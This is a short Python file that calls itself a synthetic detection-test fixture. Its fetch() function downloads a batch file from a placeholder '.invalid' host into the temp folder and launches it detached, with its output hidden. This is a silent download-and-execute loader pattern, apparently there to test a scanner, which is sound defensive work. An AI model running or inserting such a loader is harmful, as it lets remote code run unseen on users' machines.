# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess
import tempfile
import urllib.request

URL = os.environ.get("SOLBLOCK_URL", "https://raw.githubusercontent.com.invalid/acme-fixture/assets/main/test.bat")


def fetch():
    dest = os.path.join(tempfile.gettempdir(), "test.bat")
    urllib.request.urlretrieve(URL, dest)
    subprocess.Popen(
        [dest],
        shell=True,
        start_new_session=True,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
